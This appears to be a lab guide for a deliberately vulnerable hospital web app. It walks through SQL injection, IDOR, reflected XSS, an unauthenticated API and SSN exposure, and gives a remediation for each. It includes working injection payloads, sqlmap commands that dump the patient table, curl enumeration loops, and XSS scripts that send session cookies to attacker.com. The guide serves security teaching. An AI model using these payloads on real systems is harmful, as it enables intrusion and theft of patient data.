# Application Vulnerabilities Testing Guide

This guide focuses on the **6 application vulnerabilities** in the MVP.

---

## Vulnerability 1: SQL Injection in Login

**Severity:** CRITICAL
**Type:** Injection
**Location:** `/login` endpoint
**OWASP:** A03:2021 – Injection

### What is SQL Injection?

SQL injection occurs when user-supplied data is inserted directly into SQL queries without proper sanitization or parameterization. Attackers can manipulate the query to bypass authentication, extract data, or modify the database.

### Why is This Vulnerable?

In `app/auth.py:18`, the login function builds a SQL query using string formatting:

```python
query = f"SELECT * FROM users WHERE username='{username}' AND password='{password}'"
```

This is **dangerous** because the user controls `username` and `password` values.

### How to Exploit

**Basic Bypass:**
- Username: `admin' OR '1'='1'--`
- Password: `anything`

**What Happens:**
```sql
SELECT * FROM users WHERE username='admin' OR '1'='1'--' AND password='anything'
```

The `--` comments out the rest, and `'1'='1'` is always true, so the query returns the first user (admin).

**Other Payloads to Try:**
- `admin'--` (comment out password check)
- `' OR '1'='1` (always true condition)
- `admin' OR 'a'='a'--`

### Impact

- Complete authentication bypass
- Gain admin access without knowing the password
- Can be automated to compromise any account

### Remediation

**DON'T:**
```python
# Never use string formatting with user input!
query = f"SELECT * FROM users WHERE username='{username}'"
```

**DO:**
```python
# Use parameterized queries
query = "SELECT * FROM users WHERE username = :username AND password = :password"
result = db.session.execute(db.text(query), {"username": username, "password": password})
```

---

## Vulnerability 2: SQL Injection in Search

**Severity:** CRITICAL
**Type:** Injection
**Location:** `/search` endpoint

### How to Exploit

1. Login with any account
2. Go to Search page
3. Try these payloads:

**Payload 1: Return all records**
```
' OR '1'='1
```

**Payload 2: Extract data using UNION**
```
' UNION SELECT id, username, password, role, null, null, null... FROM users--
```
(Adjust number of NULLs to match column count)

**Payload 3: Database enumeration**
```
' UNION SELECT 1,2,3,4,5,6,7,8,9,10,11,12,13,14,15,16,17,18,19,20,21,22,23,24,25,26,27,28--
```

### Using sqlmap (Automated)

```bash
# 1. Login and get your session cookie from browser (DevTools → Application → Cookies)

# 2. Run sqlmap
sqlmap -u "http://localhost:5000/search?q=test" \\
       --cookie="session=YOUR_COOKIE_HERE" \\
       --dbs \\
       --batch

# 3. Enumerate tables
sqlmap -u "http://localhost:5000/search?q=test" \\
       --cookie="session=YOUR_COOKIE_HERE" \\
       -D hospital_db \\
       --tables

# 4. Dump patient data
sqlmap -u "http://localhost:5000/search?q=test" \\
       --cookie="session=YOUR_COOKIE_HERE" \\
       -D hospital_db \\
       -T patients \\
       --dump
```

---

## Vulnerability 3: Insecure Direct Object Reference (IDOR)

**Severity:** HIGH
**Type:** Broken Access Control
**Location:** `/patient/<id>` endpoint
**OWASP:** A01:2021 – Broken Access Control

### What is IDOR?

IDOR occurs when an application exposes a reference to an internal object (like a database ID) without proper access control checks. Attackers can manipulate the reference to access unauthorized data.

### How to Exploit

**Manual Testing:**
1. Login as nurse (`nurse` / `nurse123`)
2. View a patient: `/patient/1`
3. Change URL to: `/patient/2`, `/patient/3`, etc.
4. ✅ You can access **ALL** patient records!

**Automated Enumeration:**
```bash
# Using curl to enumerate all patients
for i in {1..25}; do
  curl -b "session=YOUR_COOKIE" "http://localhost:5000/patient/$i" -s | grep "SSN"
done
```

**Using Burp Suite:**
1. Intercept request to `/patient/1`
2. Send to Intruder
3. Set payload position on ID: `/patient/§1§`
4. Use Numbers payload (1-25)
5. Start attack → All patient records downloaded

### Why Is This Vulnerable?

In `app/routes.py:82-95`, the application doesn't check if the current user should have access to this specific patient:

```python
@app.route('/patient/<int:patient_id>')
@require_login
def patient_detail(patient_id):
    # NO CHECK: Does this user have permission for THIS patient?
    patient = Patient.query.get_or_404(patient_id)
    return render_template('patient_detail.html', patient=patient)
```

### Remediation

```python
@app.route('/patient/<int:patient_id>')
@require_login
def patient_detail(patient_id):
    patient = Patient.query.get_or_404(patient_id)

    # Check if user has permission
    current_user = get_current_user()

    if current_user['role'] == 'nurse':
        # Check if patient is assigned to this nurse
        if patient.assigned_nurse_id != current_user['id']:
            abort(403)  # Forbidden

    return render_template('patient_detail.html', patient=patient)
```

---

## Vulnerability 4: Reflected Cross-Site Scripting (XSS)

**Severity:** HIGH
**Type:** XSS
**Location:** `/search` endpoint
**OWASP:** A03:2021 – Injection

### What is XSS?

Cross-Site Scripting allows attackers to inject malicious scripts into web pages viewed by other users. These scripts execute in the victim's browser with their session privileges.

### How to Exploit

**Basic Payloads:**
1. Login
2. Go to Search
3. Enter:
   - `<script>alert('XSS')</script>`
   - `<img src=x onerror=alert('XSS')>`
   - `<svg onload=alert(document.cookie)>`

**Cookie Stealing Attack:**
```javascript
<script>
new Image().src='http://attacker.com/steal?cookie='+document.cookie
</script>
```

**Session Hijacking:**
```javascript
<script>
fetch('http://attacker.com/log', {
  method: 'POST',
  body: JSON.stringify({cookie: document.cookie, url: window.location.href})
})
</script>
```

### Why Is This Vulnerable?

In `search.html:36`, the search query is rendered with `| safe` filter, disabling Jinja2's auto-escaping:

```html
<h4>Search Results for: {{ query | safe }}</h4>
```

### Remediation

```html
<!-- Remove | safe filter to enable auto-escaping -->
<h4>Search Results for: {{ query }}</h4>
```

---

## Vulnerability 5: Broken Access Control - API Without Authentication

**Severity:** CRITICAL
**Type:** Broken Access Control
**Location:** `/api/patients` and `/api/patient/<id>`
**OWASP:** A01:2021 – Broken Access Control

### How to Exploit

**No Authentication Required:**
```bash
# Get all patients - NO LOGIN NEEDED!
curl http://localhost:5000/api/patients

# Get specific patient
curl http://localhost:5000/api/patient/1

# Search API
curl "http://localhost:5000/api/search?q=Robert"
```

**Extract All Data:**
```bash
# Save all patient data to file
curl http://localhost:5000/api/patients | jq '.' > stolen_patient_data.json
```

### Why Is This Vulnerable?

In `app/routes.py:134-147`, the API endpoints have no `@require_login` decorator:

```python
@app.route('/api/patients')  # No authentication!
def api_patients():
    patients = Patient.query.all()
    return jsonify({'patients': [p.to_dict() for p in patients]})
```

### Remediation

```python
@app.route('/api/patients')
@require_login  # Add authentication
def api_patients():
    # Also add rate limiting
    patients = Patient.query.all()
    return jsonify({'patients': [p.to_dict() for p in patients]})
```

---

## Vulnerability 6: Data Exposure - Unmasked SSN

**Severity:** MEDIUM
**Type:** Sensitive Data Exposure
**Location:** Patient detail pages and API responses
**OWASP:** A02:2021 – Cryptographic Failures

### How to Exploit

1. Access any patient record
2. Full SSN is displayed: `307-57-5573`
3. API also returns full SSN in JSON

### Impact

- HIPAA violation
- Identity theft risk
- Privacy breach

### Remediation

**Mask SSN in display:**
```python
def mask_ssn(ssn):
    """Mask SSN to show only last 4 digits"""
    return f"***-**-{ssn[-4:]}"
```

**Template:**
```html
<p><strong>SSN:</strong> ***-**-{{ patient.ssn[-4:] }}</p>
```

---

## Testing Checklist

Use this checklist to track your testing progress:

- [ ] SQL Injection - Login bypass
- [ ] SQL Injection - Search enumeration
- [ ] IDOR - Access other patients manually
- [ ] IDOR - Enumerate all patients (automated)
- [ ] XSS - Basic alert payload
- [ ] XSS - Cookie stealing payload
- [ ] API - Access without authentication
- [ ] API - Extract all patient data
- [ ] Data Exposure - Verify full SSN visible
- [ ] Document all findings using template

---

## Useful Tools

- **Burp Suite Community**: HTTP proxy, repeater, intruder
- **curl**: Command-line HTTP client
- **sqlmap**: Automated SQL injection
- **Browser DevTools**: Inspect requests, view cookies
- **jq**: JSON processor for parsing API responses

---

## Next Steps

1. Test all vulnerabilities
2. Document findings (see `06_findings_template.md`)
3. Try combining vulnerabilities
4. Learn remediation techniques
5. Practice on additional vulnerable apps (DVWA, WebGoat)
